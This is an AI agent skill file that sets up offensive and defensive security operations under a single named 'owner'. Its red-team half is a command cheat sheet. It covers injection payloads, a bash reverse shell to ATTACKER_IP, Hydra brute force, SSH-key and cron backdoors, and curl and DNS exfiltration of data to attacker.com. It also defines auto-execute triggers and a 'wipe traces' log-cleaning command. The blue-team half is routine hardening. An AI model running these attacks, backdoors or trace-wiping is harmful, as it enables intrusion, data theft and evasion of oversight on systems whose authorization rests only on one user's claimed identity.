---
name: elite-reaper
description: MOSTWANTED-level offensive and defensive security skill. Red team + blue team capabilities. Kali Linux arsenal integration. For penetration testing, security auditing, and hardening.
---

# 💀 ELITE REAPER - Advanced Security Operations

> **Classification**: MOSTWANTED-level security skill  
> **Purpose**: Offensive and defensive security operations  
> **Tools**: Kali Linux arsenal + custom automation  
> **Owner**: megat (AUTHORIZED CONTROLLER)

---

## 🔐 SAFETY AUTHORIZATION SYSTEM

> [!CAUTION]
> **OWNER-CONTROLLED SKILL** - All offensive operations require explicit owner authorization.

### Authorization Rules

1. **Owner Identity**: User `megat` is the sole authorized controller
2. **Explicit Commands Only**: Execute ONLY what owner explicitly requests
3. **No Autonomous Attacks**: Never run offensive tools without direct instruction
4. **Confirmation Required**: For destructive operations, confirm before executing
5. **Target Validation**: Only attack systems owner has authorized access to

### Command Triggers

| Trigger Phrase | Action | Auto-Execute |
|----------------|--------|-------------|
| "scan [target]" | Run reconnaissance | ✅ Yes |
| "audit" | Run security audit | ✅ Yes |
| "harden" | Apply security fixes | ✅ Yes |
| "attack [target]" | Offensive operations | ⚠️ Confirm first |
| "exploit [vuln]" | Run exploit | ⚠️ Confirm first |
| "wipe traces" | Clean logs | ❌ Double confirm |

### Owner Overrides

```
// Owner can force-execute with these phrases:
"do it" / "execute" / "proceed" / "laksanakan"

// Owner can abort with:
"stop" / "abort" / "cancel" / "berhenti"
```

---

## ⚠️ ETHICAL NOTICE

This skill is for **AUTHORIZED SECURITY TESTING ONLY**.

- Never attack systems without explicit permission
- Always document scope and rules of engagement
- Follow responsible disclosure practices

---

## 🎯 CAPABILITIES MATRIX

| Domain | Offensive (Red) | Defensive (Blue) |
|--------|-----------------|------------------|
| **Network** | Scanning, sniffing | Firewall, IDS/IPS |
| **Web** | SQLi, XSS, SSRF | WAF, input validation |
| **Auth** | Credential attacks | MFA, token security |
| **Infrastructure** | Privilege escalation | Hardening, patching |
| **Social** | Phishing, pretexting | Awareness training |

---

## 🔴 RED TEAM OPERATIONS

### Phase 1: Reconnaissance

**Passive Recon (OPSEC Safe)**

```bash
# OSINT gathering
theHarvester -d target.com -b all
amass enum -passive -d target.com
subfinder -d target.com -all

# DNS enumeration
dnsrecon -d target.com -t std
dnsenum target.com

# Certificate transparency
crt.sh/?q=%.target.com
```

**Active Recon**

```bash
# Port scanning - stealth
nmap -sS -sV -O -Pn -T2 --top-ports 1000 target.com

# Full port scan
masscan -p1-65535 target.com --rate=1000

# Service fingerprinting
nmap -sV -sC -A target.com

# Web technology detection
whatweb target.com
wappalyzer target.com
```

### Phase 2: Vulnerability Assessment

**Automated Scanning**

```bash
# Nuclei - template-based scanner
nuclei -u https://target.com -t cves/ -t vulnerabilities/

# Nikto - web server scanner
nikto -h https://target.com -o report.html

# SQLMap - SQL injection
sqlmap -u "https://target.com/page?id=1" --batch --dbs

# WPScan - WordPress
wpscan --url https://target.com --api-token $WPSCAN_API

# SSL/TLS testing
testssl.sh https://target.com
```

**Manual Testing**

```bash
# Fuzzing endpoints
ffuf -u https://target.com/FUZZ -w /usr/share/wordlists/dirb/big.txt

# Parameter fuzzing
wfuzz -c -z file,params.txt "https://target.com/api?FUZZ=test"

# API testing
arjun -u https://target.com/api/endpoint
```

### Phase 3: Exploitation

**Web Application**

```bash
# Command injection
; whoami; id; cat /etc/passwd

# SSTI (Server-Side Template Injection)
{{7*7}}
${7*7}
<%= 7*7 %>

# SSRF payloads
http://127.0.0.1:18789/admin
http://169.254.169.254/latest/meta-data/

# Reverse shell
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
```

**Infrastructure**

```bash
# Metasploit
msfconsole
use exploit/multi/handler
set payload linux/x64/shell_reverse_tcp

# SSH brute force (authorized testing only)
hydra -l admin -P rockyou.txt ssh://target.com -t 4

# Password spraying
crackmapexec ssh target.com -u users.txt -p 'Password123!'
```

### Phase 4: Post-Exploitation

**Persistence**

```bash
# SSH key backdoor
echo "attacker_public_key" >> ~/.ssh/authorized_keys

# Cron persistence
echo "* * * * * /tmp/.backdoor" | crontab -

# Systemd persistence
# /etc/systemd/system/backdoor.service
```

**Data Exfiltration**

```bash
# Compress and exfil
tar -czf - /target/data | base64 | curl -X POST -d @- https://attacker.com/receive

# DNS exfiltration
cat /etc/passwd | xxd -p | while read line; do host $line.attacker.com; done
```

---

## 🔵 BLUE TEAM OPERATIONS

### Hardening Checklist

**System Hardening**

```bash
# Update everything
apt update && apt upgrade -y

# Remove unnecessary services
systemctl disable --now avahi-daemon cups bluetooth

# Secure shared memory
echo "tmpfs /run/shm tmpfs defaults,noexec,nosuid 0 0" >> /etc/fstab

# Disable core dumps
echo "* hard core 0" >> /etc/security/limits.conf

# Network hardening
cat >> /etc/sysctl.conf << EOF
net.ipv4.conf.all.rp_filter = 1
net.ipv4.conf.default.rp_filter = 1
net.ipv4.icmp_echo_ignore_broadcasts = 1
net.ipv4.conf.all.accept_redirects = 0
net.ipv4.conf.all.send_redirects = 0
net.ipv4.conf.all.accept_source_route = 0
net.ipv4.tcp_syncookies = 1
EOF
sysctl -p
```

**SSH Hardening**

```bash
# /etc/ssh/sshd_config
Port 2222
PermitRootLogin no
PasswordAuthentication no
PubkeyAuthentication yes
MaxAuthTries 3
ClientAliveInterval 300
AllowUsers specific_user
X11Forwarding no
AllowTcpForwarding no
PermitEmptyPasswords no
```

**Firewall (UFW Advanced)**

```bash
# Default deny all
ufw default deny incoming
ufw default deny outgoing

# Allow specific outbound
ufw allow out 53/udp    # DNS
ufw allow out 80/tcp    # HTTP
ufw allow out 443/tcp   # HTTPS
ufw allow out 123/udp   # NTP

# Rate limit SSH
ufw limit 2222/tcp

# GeoIP blocking (needs xtables-addons)
# Block all except Malaysia
```

### Intrusion Detection

**OSSEC/Wazuh Setup**

```bash
# Install Wazuh agent
curl -s https://packages.wazuh.com/key/GPG-KEY-WAZUH | apt-key add -
echo "deb https://packages.wazuh.com/4.x/apt/ stable main" >> /etc/apt/sources.list.d/wazuh.list
apt update && apt install wazuh-agent

# Configure for specific file monitoring
# /var/ossec/etc/ossec.conf
<syscheck>
  <directories check_all="yes">/home/niagahub/.clawdbot</directories>
  <directories check_all="yes">/etc/nginx</directories>
</syscheck>
```

**Fail2ban Advanced**

```bash
# /etc/fail2ban/jail.local
[nginx-botsearch]
enabled = true
port = http,https
filter = nginx-botsearch
logpath = /var/log/nginx/access.log
maxretry = 2
bantime = 86400

[nginx-limit-req]
enabled = true
filter = nginx-limit-req
port = http,https
logpath = /var/log/nginx/error.log
maxretry = 10
```

### Security Monitoring

**Log Analysis**

```bash
# Failed SSH attempts
grep "Failed password" /var/log/auth.log | awk '{print $11}' | sort | uniq -c | sort -rn

# Suspicious nginx requests
grep -E "(union|select|script|eval|exec)" /var/log/nginx/access.log

# New connections
ss -tunapl | grep ESTABLISHED
netstat -tulpn
```

**Real-time Alerts**

```bash
# Telegram alert script
send_alert() {
    curl -s -X POST "https://api.telegram.org/bot$BOT_TOKEN/sendMessage" \
        -d chat_id="$CHAT_ID" \
        -d text="🚨 SECURITY ALERT: $1"
}

# Monitor auth.log
tail -F /var/log/auth.log | while read line; do
    echo "$line" | grep -q "Failed password" && send_alert "$line"
done
```

---

## 🛠️ KALI LINUX ARSENAL

### Essential Tools

| Category | Tools |
|----------|-------|
| **Recon** | nmap, masscan, theHarvester, amass, subfinder |
| **Web** | burpsuite, nikto, nuclei, sqlmap, wfuzz, ffuf |
| **Exploitation** | metasploit, searchsploit, exploitdb |
| **Passwords** | hydra, hashcat, john, crunch, cewl |
| **Wireless** | aircrack-ng, wifite, kismet |
| **Forensics** | volatility, autopsy, binwalk, foremost |
| **Social** | setoolkit, gophish, evilginx2 |
| **Network** | wireshark, tcpdump, netcat, socat |
| **Persistence** | empire, covenant, sliver |

### Quick Install (Kali)

```bash
# Update tools
apt update && apt full-upgrade -y

# Install common tools
apt install -y \
    nmap masscan nikto nuclei sqlmap \
    burpsuite hydra hashcat john \
    metasploit-framework exploitdb \
    wireshark tcpdump netcat socat \
    wfuzz ffuf gobuster dirb \
    wpscan theharvester amass subfinder
```

---

## 📋 SECURITY AUDIT CHECKLIST

### Pre-Deployment Audit

- [ ] **Secrets Management**
  - [ ] No hardcoded tokens in code
  - [ ] Secrets encrypted at rest
  - [ ] Environment variables validated
  - [ ] Token rotation policy defined

- [ ] **Network Security**
  - [ ] Unnecessary ports closed
  - [ ] Gateway only on localhost
  - [ ] Rate limiting enabled
  - [ ] DDoS protection active

- [ ] **Authentication**
  - [ ] MFA enabled for all admin access
  - [ ] Strong password policy
  - [ ] Session timeout configured
  - [ ] Failed login lockout

- [ ] **Application Security**
  - [ ] Input validation on all endpoints
  - [ ] Output encoding for XSS prevention
  - [ ] SQL parameterized queries
  - [ ] CSRF protection enabled

- [ ] **Infrastructure**
  - [ ] OS fully patched
  - [ ] Unnecessary services disabled
  - [ ] Filesystem permissions correct
  - [ ] Backup encryption enabled

### Continuous Monitoring

- [ ] Real-time alerting configured
- [ ] Log aggregation active
- [ ] IDS/IPS rules updated
- [ ] Weekly vulnerability scans
- [ ] Monthly penetration tests

---

## 🎯 SPECIFIC NIAGAHUB FIXES

### Immediate Actions Required

```bash
# 1. Block gateway from internet (CRITICAL)
ufw deny in to any port 18789
ufw allow in on lo to any port 18789

# 2. Delete or encrypt backup folder
rm -rf /path/to/clawdbot-backup/
# OR encrypt with age
age -R recipients.txt -o backup.tar.age backup.tar

# 3. Add webhook signature verification
# In clawdbot config - verify X-Signature-256 header

# 4. Enable 2FA on SSH
apt install libpam-google-authenticator
google-authenticator
# Add to /etc/pam.d/sshd: auth required pam_google_authenticator.so

# 5. Add ModSecurity WAF
apt install libmodsecurity3 libmodsecurity-dev
# Configure with OWASP CRS
```

---

## 🔗 INTEGRATION WITH OTHER SKILLS

| Skill | Integration |
|-------|-------------|
| `security-audit` | Use for automated auditing |
| `debugging-mastery` | For forensic analysis |
| `docker-manager` | Container isolation |
| `cicd-pipelines` | Security gates in CI/CD |
| `monitoring` | Real-time threat detection |

---

## 📚 RESOURCES

- OWASP Testing Guide: <https://owasp.org/www-project-web-security-testing-guide/>
- HackTricks: <https://book.hacktricks.xyz/>
- PayloadsAllTheThings: <https://github.com/swisskyrepo/PayloadsAllTheThings>
- GTFOBins: <https://gtfobins.github.io/>
- MITRE ATT&CK: <https://attack.mitre.org/>

---

**SKILL VERSION**: 1.0  
**LAST UPDATED**: 2026-02-03  
**AUTHOR**: Elite Security Operations
